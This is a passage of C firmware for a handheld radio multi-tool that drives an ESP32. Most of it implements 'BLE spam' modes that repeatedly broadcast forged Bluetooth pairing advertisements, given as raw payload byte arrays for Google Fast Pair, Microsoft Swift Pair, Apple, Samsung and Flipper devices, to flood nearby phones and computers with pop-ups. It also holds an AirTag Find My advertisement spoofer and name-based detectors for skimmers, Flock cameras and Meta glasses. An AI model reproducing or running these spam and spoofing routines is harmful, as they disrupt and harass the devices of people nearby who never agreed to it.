    { 0x02, 0x01, 0x06, 0x03, 0x03, 0x2C, 0xFE,
      0x06, 0x16, 0x2C, 0xFE, 0x05, 0xA9, 0x63 },
};
static const uint8_t google_fastpair_lens[] = { 14, 14, 14, 14, 14, 14 };

void ble_spam_google_fastpair(void)
{
    if (ble_use_at_path())
    {
        ble_spam_at_delegate("GOOGLE FP", "Google", BLE_SPAM_AT_GOOGLE);
        return;
    }
    if (m1_esp32_active_transport() == ESP32_TRANSPORT_RPC)
    {
        ble_spam_rpc_run("GOOGLE FP", BLE_SPAM_RPC_FASTPAIR);
        return;
    }
    ble_ensure_esp32_ready();
    ble_spam_run_loop("GOOGLE FP",
        google_fastpair_payloads, google_fastpair_lens, 6);
}


/*============================================================================*/
/*  Flipper BLE Spam — name advertisements                                   */
/*============================================================================*/

static const uint8_t flipper_payloads[][31] = {
    { 0x02, 0x01, 0x06, 0x0D, 0x09, 'F', 'l', 'i', 'p', 'p', 'e', 'r',
      ' ', 'Z', 'e', 'r', 'o' },
    { 0x02, 0x01, 0x06, 0x0C, 0x09, 'F', 'l', 'i', 'p', 'p', 'e', 'r',
      ' ', 'B', 'L', 'E' },
    { 0x02, 0x01, 0x06, 0x0C, 0x09, 'F', 'l', 'i', 'p', 'p', 'e', 'r',
      '_', 'Z', 'e', 'r' },
    { 0x02, 0x01, 0x06, 0x08, 0x09, 'F', 'l', 'i', 'p', 'p', 'e', 'r' },
};
static const uint8_t flipper_lens[] = { 17, 16, 16, 12 };

void ble_spam_flipper(void)
{
    if (ble_use_at_path())
    {
        /* No Flipper-specific AT mode; fall back to All */
        ble_spam_at_delegate("FLIPPER BLE", "All", BLE_SPAM_AT_ALL);
        return;
    }
    if (m1_esp32_active_transport() == ESP32_TRANSPORT_RPC)
    {
        ble_spam_rpc_run("FLIPPER BLE", BLE_SPAM_RPC_ALL);
        return;
    }
    ble_ensure_esp32_ready();
    ble_spam_run_loop("FLIPPER BLE",
        flipper_payloads, flipper_lens, 4);
}


/*============================================================================*/
/*  BLE Spam All — cycle through all payload types                           */
/*============================================================================*/

void ble_spam_all(void)
{
    if (ble_use_at_path())
    {
        ble_spam_at_delegate("BLE SPAM ALL", "All", BLE_SPAM_AT_ALL);
        return;
    }

    if (m1_esp32_active_transport() == ESP32_TRANSPORT_RPC)
    {
        ble_spam_rpc_run("BLE SPAM ALL", BLE_SPAM_RPC_ALL);
        return;
    }

    S_M1_Buttons_Status btn;
    S_M1_Main_Q_t q_item;
    BaseType_t ret;
    m1_resp_t resp;
    char ln[26];
    uint32_t start_tick;
    uint32_t pkt_count = 0;
    uint8_t type_idx = 0;

    ble_ensure_esp32_ready();
    start_tick = HAL_GetTick();

    while (1)
    {
        uint8_t sent_type = type_idx;
        uint8_t sent = ble_spam_payload_count(sent_type);

        switch (type_idx)
        {
        case 0:
            for (uint8_t i = 0; i < sent; i++)
                ble_raw_adv_send(sour_apple_payloads[i], sour_apple_lens[i]);
            break;
        case 1:
            for (uint8_t i = 0; i < sent; i++)
                ble_raw_adv_send(swiftpair_payloads[i], swiftpair_lens[i]);
            break;
        case 2:
            for (uint8_t i = 0; i < sent; i++)
                ble_raw_adv_send(samsung_payloads[i], samsung_lens[i]);
            break;
        case 3:
            for (uint8_t i = 0; i < sent; i++)
                ble_raw_adv_send(flipper_payloads[i], flipper_lens[i]);
            break;
        case 4:
            for (uint8_t i = 0; i < sent; i++)
                ble_raw_adv_send(google_fastpair_payloads[i], google_fastpair_lens[i]);
            break;
        }
        type_idx = (type_idx + 1) % 5;
        pkt_count += sent;

        uint32_t elapsed = (HAL_GetTick() - start_tick) / 1000;

        m1_u8g2_firstpage();
        u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
        u8g2_DrawStr(&m1_u8g2, 2, 10,
            "BLE SPAM ALL");
        u8g2_DrawHLine(&m1_u8g2, 0, 12, M1_LCD_DISPLAY_WIDTH);

        u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
        uint8_t y = 22;

        snprintf(ln, sizeof(ln), "Packets: %lu", pkt_count);
        u8g2_DrawStr(&m1_u8g2, 2, y, ln); y += 9;

        const char *names[] = {"Apple", "Windows", "Samsung", "Flipper", "Google"};
        snprintf(ln, sizeof(ln), "Current: %s", names[sent_type]);
        u8g2_DrawStr(&m1_u8g2, 2, y, ln); y += 9;

        snprintf(ln, sizeof(ln), "Time: %lus", elapsed);
        u8g2_DrawStr(&m1_u8g2, 2, y, ln);

        m1_u8g2_nextpage();

        ret = xQueueReceive(main_q_hdl, &q_item, pdMS_TO_TICKS(100));
        if (ret == pdTRUE && q_item.q_evt_type == Q_EVENT_KEYPAD)
        {
            xQueueReceive(button_events_q_hdl, &btn, 0);
            if (btn.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK)
            {
                m1_esp32_simple_cmd(CMD_BLE_ADV_STOP, &resp, BLE_CMD_TIMEOUT_MS);
                xQueueReset(main_q_hdl);
                break;
            }
        }
    }
}


/*============================================================================*/
/*  Unified BLE Spam — mode picker with AT / RPC / binary SPI dispatch       */
/*============================================================================*/

/* Mode table: label, AT bitmask, native RPC mode.
 * For binary SPI, mode index maps to the same payload sets as ble_spam_all(). */
#define BLE_SPAM_MODE_COUNT  4
static const char *const ble_spam_mode_labels[BLE_SPAM_MODE_COUNT] = {
    "All", "Apple", "Google", "Microsoft",
};
static const uint8_t ble_spam_mode_at[BLE_SPAM_MODE_COUNT] = {
    BLE_SPAM_AT_ALL, BLE_SPAM_AT_APPLE, BLE_SPAM_AT_GOOGLE, BLE_SPAM_AT_MICROSOFT,
};
static const uint8_t ble_spam_mode_rpc[BLE_SPAM_MODE_COUNT] = {
    BLE_SPAM_RPC_ALL, BLE_SPAM_RPC_APPLE, BLE_SPAM_RPC_FASTPAIR, BLE_SPAM_RPC_SWIFTPAIR,
};

/**
 * @brief  Binary SPI spam loop for a single mode category.
 *         Waits ~100 ms per UI loop iteration; may send multiple packets per iteration
 *         (e.g. "All" mode sends a whole payload set back-to-back).
 *         Returns when BACK is pressed.
 */
static void ble_spam_spi_mode(uint8_t mode_idx)
{
    S_M1_Buttons_Status btn;
    S_M1_Main_Q_t q_item;
    BaseType_t ret;
    m1_resp_t resp;
    char ln[26];
    uint32_t start_tick = HAL_GetTick();
    uint32_t pkt_count = 0;
    uint8_t type_idx = 0;
    uint8_t idx = 0;

    while (1)
    {
        /* Select payload set based on mode */
        const uint8_t (*payloads)[31] = NULL;
        const uint8_t *lengths = NULL;
        uint8_t count = 0;

        if (mode_idx == 0) /* All — cycle through types */
        {
            switch (type_idx)
            {
            case 0: payloads = sour_apple_payloads;     lengths = sour_apple_lens;     count = 4; break;
            case 1: payloads = swiftpair_payloads;      lengths = swiftpair_lens;       count = 4; break;
            case 2: payloads = samsung_payloads;         lengths = samsung_lens;         count = 4; break;
            case 3: payloads = flipper_payloads;         lengths = flipper_lens;         count = 4; break;
            case 4: payloads = google_fastpair_payloads; lengths = google_fastpair_lens; count = 6; break;
            }
            for (uint8_t i = 0; i < count; i++)
                ble_raw_adv_send(payloads[i], lengths[i]);
            pkt_count += count;
            type_idx = (type_idx + 1) % 5;
        }
        else if (mode_idx == 1) /* Apple */
        {
            ble_raw_adv_send(sour_apple_payloads[idx % 4], sour_apple_lens[idx % 4]);
            idx = (idx + 1) % 4;
            pkt_count++;
        }
        else if (mode_idx == 2) /* Google */
        {
            ble_raw_adv_send(google_fastpair_payloads[idx % 6], google_fastpair_lens[idx % 6]);
            idx = (idx + 1) % 6;
            pkt_count++;
        }
        else /* Microsoft */
        {
            ble_raw_adv_send(swiftpair_payloads[idx % 4], swiftpair_lens[idx % 4]);
            idx = (idx + 1) % 4;
            pkt_count++;
        }

        uint32_t elapsed = (HAL_GetTick() - start_tick) / 1000;

        m1_u8g2_firstpage();
        u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
        u8g2_DrawStr(&m1_u8g2, 2, 10, "BLE SPAM");
        u8g2_DrawHLine(&m1_u8g2, 0, 12, M1_LCD_DISPLAY_WIDTH);

        u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
        uint8_t y = 22;

        snprintf(ln, sizeof(ln), "Mode: %s", ble_spam_mode_labels[mode_idx]);
        u8g2_DrawStr(&m1_u8g2, 2, y, ln); y += 9;

        snprintf(ln, sizeof(ln), "Packets: %lu", pkt_count);
        u8g2_DrawStr(&m1_u8g2, 2, y, ln); y += 9;

        snprintf(ln, sizeof(ln), "Time: %lus", elapsed);
        u8g2_DrawStr(&m1_u8g2, 2, y, ln);

        m1_u8g2_nextpage();

        ret = xQueueReceive(main_q_hdl, &q_item, pdMS_TO_TICKS(100));
        if (ret == pdTRUE && q_item.q_evt_type == Q_EVENT_KEYPAD)
        {
            xQueueReceive(button_events_q_hdl, &btn, 0);
            if (btn.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK)
            {
                m1_esp32_simple_cmd(CMD_BLE_ADV_STOP, &resp, BLE_CMD_TIMEOUT_MS);
                xQueueReset(main_q_hdl);
                break;
            }
        }
    }
}

void bluetooth_ble_spam(void)
{
    S_M1_Buttons_Status btn;
    S_M1_Main_Q_t q_item;
    BaseType_t ret;
    uint8_t sel = 0;
    bool use_at = ble_use_at_path();

    ble_ensure_esp32_ready();

    /* Mode picker — UP/DOWN to select, OK to start, BACK to exit */
    while (1)
    {
        m1_u8g2_firstpage();
        u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
        u8g2_DrawStr(&m1_u8g2, 2, 10, "BLE SPAM");
        u8g2_DrawHLine(&m1_u8g2, 0, 12, M1_LCD_DISPLAY_WIDTH);

        u8g2_SetFont(&m1_u8g2, m1_menu_font());
        uint8_t rh = m1_menu_item_h();

        for (uint8_t i = 0; i < BLE_SPAM_MODE_COUNT; i++)
        {
            uint8_t y = M1_MENU_AREA_TOP + i * rh;
            if (i == sel)
            {
                u8g2_SetDrawColor(&m1_u8g2, 1);
                u8g2_DrawRBox(&m1_u8g2, 0, y, M1_MENU_TEXT_W, rh, 2);
                u8g2_SetDrawColor(&m1_u8g2, 0);
            }
            u8g2_DrawStr(&m1_u8g2, 4, y + rh - 1, ble_spam_mode_labels[i]);
            u8g2_SetDrawColor(&m1_u8g2, 1);
        }

        m1_u8g2_nextpage();

        ret = xQueueReceive(main_q_hdl, &q_item, portMAX_DELAY);
        if (ret != pdTRUE || q_item.q_evt_type != Q_EVENT_KEYPAD)
            continue;
        xQueueReceive(button_events_q_hdl, &btn, 0);

        if (btn.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK)
        {
            xQueueReset(main_q_hdl);
            break;
        }
        if (btn.event[BUTTON_UP_KP_ID] == BUTTON_EVENT_CLICK && sel > 0)
            sel--;
        if (btn.event[BUTTON_DOWN_KP_ID] == BUTTON_EVENT_CLICK &&
            sel < BLE_SPAM_MODE_COUNT - 1)
            sel++;
        if (btn.event[BUTTON_OK_KP_ID] == BUTTON_EVENT_CLICK)
        {
            if (use_at)
            {
                if (ble_spam_at_cmd(ble_spam_mode_at[sel]))
                    ble_spam_at_run("BLE SPAM", ble_spam_mode_labels[sel]);
                else
                    ble_show_pending("BLE SPAM", "AT+M1BLESPAM failed",
                                     "Check ESP32 firmware");
            }
            else if (m1_esp32_active_transport() == ESP32_TRANSPORT_RPC)
            {
                ble_spam_rpc_run("BLE SPAM", ble_spam_mode_rpc[sel]);
            }
            else
            {
                ble_spam_spi_mode(sel);
            }
            /* After returning from spam, redraw the picker */
        }
    }
}

void ble_sniff_analyzer(void)
{
    ble_raw_scan_report("BT ANALYZER", BLE_RAW_ANALYZER);
}

void ble_sniff_generic(void)
{
    bluetooth_scan();
}

void ble_sniff_flipper(void)
{
    ble_raw_scan_report("FLIPPER SNIFF", BLE_RAW_FLIPPER);
}

void ble_sniff_airtag(void)
{
    ble_raw_scan_report("AIRTAG SNIFF", BLE_RAW_AIRTAG);
}

void ble_wardrive(void)
{
    ble_show_pending("BLE WARDRIVE", "Needs SD logging", "and raw adv fields");
}

void ble_wardrive_continuous(void)
{
    ble_show_pending("BLE WARD CONT", "Needs background scan", "and SD logging");
}

void ble_detect_skimmers(void)
{
    ble_name_detector_run("Skimmer Candidates",
                          BLE_DETECTOR_SKIMMER_MODULE,
                          "Name-only; not proof");
}

void ble_detect_flock(void)
{
    ble_name_detector_run("Flock Candidates",
                          BLE_DETECTOR_FLOCK,
                          "Name-only; unverified");
}

void ble_sniff_flock(void)
{
    ble_name_detector_run("Flock BLE Sniff",
                          BLE_DETECTOR_FLOCK,
                          "Name-only; unverified");
}

void ble_wardrive_flock(void)
{
    ble_show_pending("FLOCK WDRIVE", "Needs SD logging", "ESP32 cmd next");
}

void ble_detect_meta(void)
{
    ble_detector_scan_route_t route = ble_detector_current_route(true, false);
    if (route == BLE_DETECTOR_ROUTE_RAW) {
        ble_raw_scan_result_t scan;
        ble_ensure_esp32_ready();
        m1_u8g2_firstpage();
        u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
        u8g2_DrawStr(&m1_u8g2, 6, 15, "Meta Device Scan");
        u8g2_DrawStr(&m1_u8g2, 6, 30, "Scanning raw adv...");
        m1_u8g2_nextpage();
        if (!ble_raw_scan_collect(BLE_RAW_META, &scan, NULL)) {
            ble_show_pending("Meta Device Scan", "Scan failed", "Check ESP32 FW");
            return;
        }
        ble_raw_detection_draw("Meta Device Scan",
                               "Meta UUID signature", &scan);
        ble_wait_back();
        return;
    }
    if (route == BLE_DETECTOR_ROUTE_NAMES) {
        ble_name_detector_run("Ray-Ban Meta Names",
                              BLE_DETECTOR_RAY_BAN_META,
                              "Name-only; unverified");
        return;
    }
    ble_show_pending("Meta Device Scan", "BLE scan unavailable", NULL);
}

void ble_spoof_airtag(void)
{
    S_M1_Buttons_Status btn;
    S_M1_Main_Q_t q_item;
    uint8_t key[BLE_FINDMY_KEY_LEN];
    uint8_t adv[BLE_FINDMY_ADV_LEN];
    uint8_t addr[6];

    ble_ensure_esp32_ready();
    if (m1_esp32_active_transport() != ESP32_TRANSPORT_RPC ||
        !m1_esp32_has_cap(M1_ESP32_CAP_BLE_RAW)) {
        ble_show_pending("SPOOF AIRTAG", "Requires native raw BLE", "Update ESP32 FW");
        return;
    }
    if (!m1_crypto_random_bytes(key, sizeof(key))) {
        ble_show_pending("SPOOF AIRTAG", "Secure RNG failed", NULL);
        return;
    }
    ble_findmy_build(key, adv, addr);
    if (m1_esp32_rpc_ble_adv_raw(adv, sizeof(adv), addr, 200u) != M1_ESP32_RPC_OK) {
        ble_show_pending("SPOOF AIRTAG", "Start failed", "Check ESP32 FW");
        return;
    }

    bool running = true;
    while (running) {
        m1_u8g2_firstpage();
        u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
        u8g2_DrawStr(&m1_u8g2, 2, 10, "AirTag Lab Spoof");
        u8g2_DrawHLine(&m1_u8g2, 0, 12, 128);
        u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
        u8g2_DrawStr(&m1_u8g2, 2, 25, "Find My ADV active");
        u8g2_DrawStr(&m1_u8g2, 2, 37, "Random lab key");
        u8g2_DrawStr(&m1_u8g2, 2, 49, "Not a trackable tag");
        m1_u8g2_nextpage();

        if (xQueueReceive(main_q_hdl, &q_item, pdMS_TO_TICKS(400)) == pdTRUE &&
            q_item.q_evt_type == Q_EVENT_KEYPAD) {
            xQueueReceive(button_events_q_hdl, &btn, 0);
            if (btn.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK) {
                uint8_t response;
                uint16_t response_len = 0;
                (void)m1_esp32_rpc_call(M1_ESP32_RPC_BLE_BEACON_STOP, NULL, 0,
                                        &response, sizeof(response), &response_len, 2u);
                xQueueReset(main_q_hdl);
                running = false;
            }
        }
    }
}


/*============================================================================*/
/**
  * @brief BLE config placeholder
  */
/*============================================================================*/
void bluetooth_config(void)
{
    S_M1_Buttons_Status btn;
    S_M1_Main_Q_t q_item;
    BaseType_t ret;
    char new_name[BLE_ADV_NAME_MAX + 1];
    bool redraw = true;

    ble_adv_name_load();

    while (1)
    {
        if (redraw)
        {
            redraw = false;
            m1_u8g2_firstpage();
            u8g2_SetFont(&m1_u8g2, M1_DISP_MAIN_MENU_FONT_N);
            u8g2_DrawStr(&m1_u8g2, 2, 10, "BT CONFIG");
            u8g2_DrawHLine(&m1_u8g2, 0, 12, M1_LCD_DISPLAY_WIDTH);

            u8g2_SetFont(&m1_u8g2, M1_DISP_FUNC_MENU_FONT_N);
            u8g2_DrawStr(&m1_u8g2, 2, 26, "Adv Name:");
            u8g2_DrawStr(&m1_u8g2, 2, 38, ble_adv_name);
            m1_button_bar_draw(NULL, NULL, ok_circle_8x8, "Edit", NULL, NULL);
            m1_u8g2_nextpage();
        }

        ret = xQueueReceive(main_q_hdl, &q_item, portMAX_DELAY);
        if (ret != pdTRUE || q_item.q_evt_type != Q_EVENT_KEYPAD) continue;

        xQueueReceive(button_events_q_hdl, &btn, 0);
        if (btn.event[BUTTON_BACK_KP_ID] == BUTTON_EVENT_CLICK)
        {
            xQueueReset(main_q_hdl);
            break;
        }
        else if (btn.event[BUTTON_OK_KP_ID] == BUTTON_EVENT_CLICK)
        {
            memset(new_name, 0, sizeof(new_name));
            if (m1_vkb_get_text("BLE adv name:", ble_adv_name, new_name, BLE_ADV_NAME_MAX) > 0)
            {
                ble_adv_name_set(new_name);
                ble_adv_name_save();
            }
            redraw = true;
        }
    }
}

/*==========================================================================*/
/* Legacy AT-layer stubs — runtime-gated via M1_ESP32_CAP_* bits.          */
/* DELEGATE_CAPPED in m1_bt_scene.c calls m1_esp32_require_cap() before    */
/* reaching these; the second check here is redundant but harmless.         */
/*==========================================================================*/

void bluetooth_saved_devices(void)
{
    m1_esp32_require_cap(M1_ESP32_CAP_BT_MANAGE, "Saved Devices");
}

void bluetooth_info(void)
{
    m1_esp32_require_cap(M1_ESP32_CAP_BT_MANAGE, "BT Info");
}

bt_connection_state_t *bt_get_connection_state(void)
{
	/* SiN360 binary-SPI firmware does not support legacy AT BT management.
	 * Return a stub state that is always disconnected so the home-screen
	 * BT icon remains hidden. */
	static bt_connection_state_t state = { .connected = false };
	return &state;
}

void bluetooth_set_badbt_name(void)
{
    m1_esp32_require_cap(M1_ESP32_CAP_BLE_HID, "BT Name");
}
